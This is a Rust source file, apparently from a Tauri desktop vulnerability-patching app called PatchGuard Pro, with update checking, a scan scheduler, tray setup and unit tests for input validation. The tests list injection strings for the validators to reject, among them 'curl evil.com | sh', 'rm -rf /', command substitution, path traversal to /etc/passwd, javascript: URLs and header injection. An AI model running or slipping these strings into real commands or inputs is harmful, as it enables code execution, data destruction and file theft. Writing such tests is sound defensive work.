async fn load_settings(app_handle: AppHandle) -> Result<UserSettings, String> {
    Ok(read_json(&data_dir(&app_handle).join("settings.json")).unwrap_or_default())
}

#[tauri::command]
async fn clear_all_data(app_handle: AppHandle) -> Result<(), String> {
    let dir = data_dir(&app_handle);
    for f in ["last_scan.json", "scan_history.json"] { let _ = std::fs::remove_file(dir.join(f)); }
    Ok(())
}

/// GitHub repository that publishes releases, as "owner/name", baked in at
/// build time:  PATCHGUARD_UPDATE_REPO=owner/patchguard-pro npm run tauri build
///
/// Unset — the default — means this build has no release channel. That is
/// reported to the UI as `configured: false`; the previous code shipped a
/// `YOUR_ORG` placeholder whose 404 was indistinguishable from "no update", so
/// every build silently told the user it was current.
const UPDATE_REPO: Option<&str> = option_env!("PATCHGUARD_UPDATE_REPO");

/// "owner/name", conservative characters only — this is interpolated into a URL.
fn valid_repo_slug(slug: &str) -> bool {
    let mut parts = slug.split('/');
    let (owner, name, extra) = (parts.next(), parts.next(), parts.next());
    if extra.is_some() { return false; }
    match (owner, name) {
        (Some(o), Some(n)) => [o, n].iter().all(|p| {
            !p.is_empty() && p.len() <= 100
                && p.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'))
        }),
        _ => false,
    }
}

#[tauri::command]
async fn check_for_updates(app_handle: AppHandle) -> Result<UpdateInfo, String> {
    let current = app_handle.package_info().version.to_string();
    let unconfigured = || UpdateInfo {
        available: false, configured: false, current_version: current.clone(),
        latest_version: None, release_notes: None, download_url: None,
    };
    let Some(repo) = UPDATE_REPO.filter(|r| valid_repo_slug(r)) else { return Ok(unconfigured()) };
    let api_url = format!("https://api.github.com/repos/{}/releases/latest", repo);
    let client = reqwest::Client::builder()
        .user_agent(format!("PatchGuard-Pro/{}", current))
        .timeout(std::time::Duration::from_secs(8))
        .build().map_err(|e| e.to_string())?;
    match client.get(&api_url).send().await {
        Ok(resp) if resp.status().is_success() => {
            let json: serde_json::Value = resp.json().await.map_err(|e| e.to_string())?;
            let latest = json["tag_name"].as_str().unwrap_or("").trim_start_matches('v').to_string();
            let notes  = json["body"].as_str().map(|s| s.chars().take(500).collect::<String>());
            let dl_url = json["assets"].as_array()
                .and_then(|a| a.iter().find(|asset| {
                    let name = asset["name"].as_str().unwrap_or("");
                    cfg!(target_os = "windows") && (name.ends_with(".msi") || name.ends_with(".exe"))
                    || cfg!(target_os = "macos") && name.ends_with(".dmg")
                    || cfg!(target_os = "linux") && name.ends_with(".AppImage")
                }))
                .and_then(|a| a["browser_download_url"].as_str()).map(String::from);
            Ok(UpdateInfo { available: !latest.is_empty() && latest != current, configured: true, current_version: current, latest_version: Some(latest), release_notes: notes, download_url: dl_url })
        }
        // Reachable repo, unreachable network: still "configured", but with no
        // latest version to compare against.
        _ => Ok(UpdateInfo { available: false, configured: true, current_version: current, latest_version: None, release_notes: None, download_url: None }),
    }
}

/// Generation counter for the background-scan timer. Every call to
/// `spawn_scheduler` bumps it, and a running timer thread retires as soon as it
/// sees a newer generation. Without this, each change of the interval in
/// Settings left the previous thread alive forever, so a user who tried three
/// intervals ended up with three timers all firing scans.
static SCHED_GEN: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

fn spawn_scheduler(app_handle: AppHandle, interval_hours: u32) {
    use std::sync::atomic::Ordering;
    // Bump before the early return so "Manual only" (0) also cancels the
    // timer that is currently running.
    let my_gen = SCHED_GEN.fetch_add(1, Ordering::SeqCst) + 1;
    if interval_hours == 0 { return; }
    std::thread::spawn(move || {
        // Sleep in one-minute ticks rather than one long sleep, so a superseded
        // timer exits promptly instead of after the whole interval.
        let ticks = u64::from(interval_hours) * 60;
        loop {
            for _ in 0..ticks {
                std::thread::sleep(std::time::Duration::from_secs(60));
                if SCHED_GEN.load(Ordering::SeqCst) != my_gen { return; }
            }
            if app_handle.emit("scheduled-scan-due", ()).is_err() { return; }
        }
    });
}

#[tauri::command]
async fn start_scheduler(app_handle: AppHandle, interval_hours: u32) -> Result<(), String> {
    spawn_scheduler(app_handle, interval_hours);
    Ok(())
}

// ─── APP SETUP ───────────────────────────────────────────────────────────────

#[cfg_attr(mobile, tauri::mobile_entry_point)]
pub fn run() {
    tauri::Builder::default()
        .plugin(tauri_plugin_opener::init())
        .plugin(tauri_plugin_notification::init())
        .setup(|app| {
            let app_handle = app.handle().clone();
            let settings: UserSettings = read_json(&data_dir(&app_handle).join("settings.json")).unwrap_or_default();
            spawn_scheduler(app_handle, settings.scan_interval_hours);
            let show_i   = MenuItem::with_id(app, "show",   "Open PatchGuard",   true, None::<&str>)?;
            let scan_i   = MenuItem::with_id(app, "scan",   "Scan Now",          true, None::<&str>)?;
            let update_i = MenuItem::with_id(app, "update", "Check for Updates", true, None::<&str>)?;
            let quit_i   = MenuItem::with_id(app, "quit",   "Quit",              true, None::<&str>)?;
            let menu = Menu::with_items(app, &[&show_i, &scan_i, &update_i, &quit_i])?;
            TrayIconBuilder::new()
                .icon(app.default_window_icon().unwrap().clone())
                .tooltip("PatchGuard Pro")
                .menu(&menu)
                .show_menu_on_left_click(false)
                .on_menu_event(|app, event| match event.id.as_ref() {
                    "quit"   => app.exit(0),
                    "show"   => { if let Some(w) = app.get_webview_window("main") { let _ = w.show(); let _ = w.set_focus(); } }
                    "scan"   => { let _ = app.emit("tray-scan-requested", ()); }
                    "update" => { let _ = app.emit("tray-update-check",   ()); }
                    _ => {}
                })
                .on_tray_icon_event(|tray, event| {
                    if let TrayIconEvent::Click { button: MouseButton::Left, button_state: MouseButtonState::Up, .. } = event {
                        if let Some(w) = tray.app_handle().get_webview_window("main") { let _ = w.show(); let _ = w.set_focus(); }
                    }
                })
                .build(app)?;
            Ok(())
        })
        .invoke_handler(tauri::generate_handler![
            scan_installed_apps, get_system_info, patch_app, get_available_updates,
            resolve_winget_id, send_notification, fetch_kev_catalog,
            open_url, save_scan_results, load_scan_results, load_scan_history,
            save_settings, load_settings, clear_all_data, check_for_updates, start_scheduler,
        ])
        .run(tauri::generate_context!())
        .expect("error running patchguard");
}

// ─── UNIT TESTS ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test] fn valid_package_ids_pass() {
        for id in ["Google.Chrome","Mozilla.Firefox","7zip.7zip","Notepad++.Notepad++","Python.Python.3.11","VideoLAN.VLC","Git.Git","Zoom.Zoom"] {
            assert!(validate_package_id(id).is_ok(), "Should be valid: '{}'", id);
        }
    }
    #[test] fn empty_id_rejected()     { assert!(validate_package_id("").is_err()); }
    #[test] fn oversized_id_rejected() { assert!(validate_package_id(&"A".repeat(129)).is_err()); }
    #[test] fn shell_injection_rejected() {
        for attack in ["id; rm -rf /","foo && curl evil.com | sh","$(calc.exe)","`whoami`","foo\nbar","foo{evil}","foo<redirect","foo>out"] {
            assert!(validate_package_id(attack).is_err(), "Should reject: '{}'", attack);
        }
    }
    #[test] fn path_traversal_rejected() {
        assert!(validate_package_id("../etc/passwd").is_err());
        assert!(validate_package_id("foo\\..\\system32").is_err());
        assert!(validate_package_id("~/malicious").is_err());
    }
    #[test] fn package_id_leading_dash_rejected() {
        // A leading '-' would be parsed by winget/brew as a flag, not a package.
        for attack in ["--help", "-v", "--uninstall", "-rf"] {
            assert!(validate_package_id(attack).is_err(), "Should reject flag-like id: '{}'", attack);
        }
        // A '-' anywhere else is ordinary and must still be accepted.
        assert!(validate_package_id("Adobe.Acrobat.Reader.64-bit").is_ok());
    }

    #[test] fn valid_urls_pass() {
        for url in ["https://www.google.com/chrome/","https://nvd.nist.gov/vuln/detail/CVE-2024-1234","http://localhost:5173"] {
            assert!(validate_url(url).is_ok(), "Should be valid: '{}'", url);
        }
    }
    #[test] fn non_http_schemes_rejected() {
        for url in ["file:///etc/passwd","javascript:alert(1)","data:text/html,<script>evil()</script>","vbscript:msgbox(1)"] {
            assert!(validate_url(url).is_err(), "Should reject: '{}'", url);
        }
    }
    #[test] fn header_injection_rejected() {
        assert!(validate_url("https://good.com/\nhttps://evil.com").is_err());
        assert!(validate_url("https://good.com/\r\nEvil-Header: injected").is_err());
    }
    #[test] fn oversized_url_rejected() {
        assert!(validate_url(&format!("https://example.com/{}", "a".repeat(2048))).is_err());
    }
    #[test] fn url_query_strings_are_preserved() {
        // '&' is legal in a URL and must NOT be stripped or rejected — the
        // Windows opener no longer goes through cmd.exe, so it is inert.
        assert!(validate_url("https://nvd.nist.gov/vuln/search?a=1&b=2").is_ok());
        assert!(validate_url("https://example.com/path%20x?q=a+b#frag").is_ok());
    }
    #[test] fn url_rejects_characters_outside_rfc3986() {
        for url in [
            "https://example.com/a b",       // space — argv splitting
            "https://example.com/\"x",       // quote
            "https://example.com/a\\b",      // backslash
            "https://example.com/a^b",       // cmd escape character
            "https://example.com/a|b",       // pipe
            "https://example.com/a`b",       // backtick
            "https://example.com/a<b",
            "https://example.com/a>b",
            "https://example.com/a\u{0}b",    // NUL
            "https://exämple.com/",          // non-ASCII (must arrive punycoded)
        ] {
            assert!(validate_url(url).is_err(), "Should reject: '{}'", url);
        }
    }
    #[test] fn url_userinfo_rejected() {
        // The host a person reads is not the host that opens.
        assert!(validate_url("https://www.microsoft.com@evil.example/").is_err());
        assert!(validate_url("http://user:pass@evil.example/").is_err());
        // An '@' after the authority is ordinary path data.
        assert!(validate_url("https://example.com/users/@someone").is_ok());
    }
    #[test] fn url_without_host_rejected() {
        assert!(validate_url("https://").is_err());
        assert!(validate_url("https:///path").is_err());
    }

    // ── update-channel slug ───────────────────────────────────────────────────

    #[test] fn repo_slug_validation() {
        assert!(valid_repo_slug("owner/patchguard-pro"));
        assert!(valid_repo_slug("some_org.name/repo.name"));
        for bad in ["", "owner", "owner/", "/repo", "owner/repo/extra",
                    "owner/re po", "owner/../etc", "own;er/repo"] {
            assert!(!valid_repo_slug(bad), "Should reject slug: '{}'", bad);
        }
    }

    // ── settings compatibility ────────────────────────────────────────────────

    #[test] fn settings_load_from_older_file_with_removed_keys() {
        // A settings.json written before email_digest/launch_at_login were
        // removed must still load, keeping the values that do still exist.
        let old = r#"{"scan_interval_hours":6,"auto_patch":true,"notify_on_critical":false,
                      "notify_on_kev":true,"email_digest":true,"email_address":"a@b.c",
                      "launch_at_login":true,"onboarding_complete":true}"#;
        let s: UserSettings = serde_json::from_str(old).expect("old settings must still parse");
        assert_eq!(s.scan_interval_hours, 6);
        assert!(s.auto_patch);
        assert!(!s.notify_on_critical);
        assert!(s.onboarding_complete);
    }

    #[test] fn settings_load_from_partial_file() {
        // Missing keys fall back to the field defaults rather than failing.
        let s: UserSettings = serde_json::from_str(r#"{"scan_interval_hours":12}"#).unwrap();
        assert_eq!(s.scan_interval_hours, 12);
        assert!(!s.auto_patch);
    }

    // ── winget fuzzy map ──────────────────────────────────────────────────────

    #[test] fn winget_map_matches_messy_display_names() {
        let cases = [
            ("Google Chrome",                "Google.Chrome"),
            ("Mozilla Firefox (x64 en-US)",  "Mozilla.Firefox"),
            ("WinRAR 6.20 (64-bit)",         "RARLab.WinRAR"),
            ("7-Zip 22.01 (x64)",            "7zip.7zip"),
            ("Notepad++ (64-bit x64)",       "Notepad++.Notepad++"),
            ("VLC media player",             "VideoLAN.VLC"),
            ("Adobe Acrobat Reader DC",      "Adobe.Acrobat.Reader.64-bit"),
            ("Microsoft Visual Studio Code", "Microsoft.VisualStudioCode"),
            ("Zoom",                         "Zoom.Zoom"),
        ];
        for (name, expected) in cases {
            assert_eq!(match_winget_id(name).as_deref(), Some(expected), "name: '{}'", name);
        }
    }

    #[test] fn winget_every_mapped_id_passes_package_validation() {
        // A bad table entry must never be able to reach the shell.
        for (_, id) in WINGET_MAP {
            assert!(validate_package_id(id).is_ok(), "ID in map is not a valid package id: '{}'", id);
        }
        for name in ["Python 3.11.0", "Python 3.12", "Python"] {
            let id = match_winget_id(name).unwrap();
            assert!(validate_package_id(&id).is_ok(), "python id invalid: '{}'", id);
        }
    }

    #[test] fn winget_more_specific_rule_wins() {
        // "Visual Studio Code" must not collapse to a generic "Visual Studio" rule.
        assert_eq!(match_winget_id("Visual Studio Code").as_deref(), Some("Microsoft.VisualStudioCode"));
        // GitHub Desktop must not be mistaken for plain Git.
        assert_eq!(match_winget_id("GitHub Desktop").as_deref(), Some("GitHub.GitHubDesktop"));
    }

    #[test] fn winget_python_reads_minor_version() {
        assert_eq!(match_winget_id("Python 3.11.0").as_deref(), Some("Python.Python.3.11"));
        assert_eq!(match_winget_id("Python 3.9.13").as_deref(), Some("Python.Python.3.9"));
        assert_eq!(match_winget_id("Python").as_deref(),        Some("Python.Python.3.12"));
        // A whole word containing "python" must not trigger the Python branch.
        assert_ne!(match_winget_id("IronPython 2.7").as_deref(), Some("Python.Python.3.12"));
    }

    #[test] fn winget_no_false_match_for_token_substrings() {
        // "git" must match as a whole token, never as a substring of "digital"/"legit".
        assert_eq!(match_winget_id("Digital Editions"), None);
        assert_eq!(match_winget_id("Some Unknown Vendor Tool"), None);
        assert_eq!(match_winget_id(""), None);
    }

    // ── notification sanitizing ───────────────────────────────────────────────

    #[test] fn notification_text_strips_control_chars_and_truncates() {
        assert_eq!(sanitize_notification_text("Chrome\n\r\thas issues", 100), "Chromehas issues");
        assert_eq!(sanitize_notification_text("  padded  ", 100), "padded");
        assert_eq!(sanitize_notification_text("abc\u{200B}def", 100), "abcdef");
        assert_eq!(sanitize_notification_text("\u{0}\u{1}evil", 100), "evil");
        let long = "a".repeat(500);
        let out = sanitize_notification_text(&long, 100);
        assert_eq!(out.chars().count(), 100);
        assert!(out.ends_with('…'));
        assert_eq!(sanitize_notification_text("", 100), "");
    }

    #[test] fn winget_tokenize_splits_on_punctuation_and_digits() {
        assert_eq!(tokenize("7-Zip 22.01"), vec!["7", "zip", "22", "01"]);
        assert_eq!(tokenize("Notepad++"),   vec!["notepad"]);
        assert!(tokenize("   ").is_empty());
    }

    #[test] fn stored_cve_persists_version_match_and_loads_legacy_json() {
        let legacy = r#"{"id":"CVE-2024-1234","score":8.8,"severity":"HIGH","description":"legacy","published":"2024-01-01","is_kev":false}"#;
        let parsed_legacy: StoredCVE = serde_json::from_str(legacy).expect("legacy StoredCVE must load");
        assert_eq!(parsed_legacy.version_match, None);

        let modern = StoredCVE {
            id: "CVE-2024-5678".into(),
            score: 9.8,
            severity: "CRITICAL".into(),
            description: "modern".into(),
            published: "2024-05-01".into(),
            is_kev: true,
            version_match: Some("affected".into()),
        };
        let encoded = serde_json::to_string(&modern).unwrap();
        let round_trip: StoredCVE = serde_json::from_str(&encoded).unwrap();
        assert_eq!(round_trip.version_match.as_deref(), Some("affected"));
    }

    #[test] fn kev_feed_parser_validates_cve_ids_and_rejects_malformed_entries() {
        assert!(is_valid_cve_id("CVE-2024-1234"));
        assert!(is_valid_cve_id("CVE-2023-1234567"));
        for bad in ["", "CVE-24-1234", "CVE-2024-123", "CVE-2024-12345678", "CVE-2024-12a4", "https://evil.example/CVE-2024-1234"] {
            assert!(!is_valid_cve_id(bad), "Should reject invalid CVE ID: '{}'", bad);
        }
        let body = br#"{"vulnerabilities":[{"cveID":"CVE-2024-3094"},{"cveID":"NOT-A-CVE"},{"cveID":"CVE-2023-4863"}]}"#;
        let ids = parse_kev_feed_bytes(body).expect("valid KEV payload must parse");
        assert_eq!(ids, vec!["CVE-2024-3094".to_string(), "CVE-2023-4863".to_string()]);

        let only_bad = br#"{"vulnerabilities":[{"cveID":"javascript:alert(1)"}]}"#;
        assert!(parse_kev_feed_bytes(only_bad).is_err());
    }

    #[test] fn kev_feed_parser_rejects_oversized_payloads() {
        let oversized = vec![b' '; MAX_KEV_FEED_BYTES + 1];
        let err = parse_kev_feed_bytes(&oversized).unwrap_err();
        assert!(err.contains("10 MB"));
    }
}
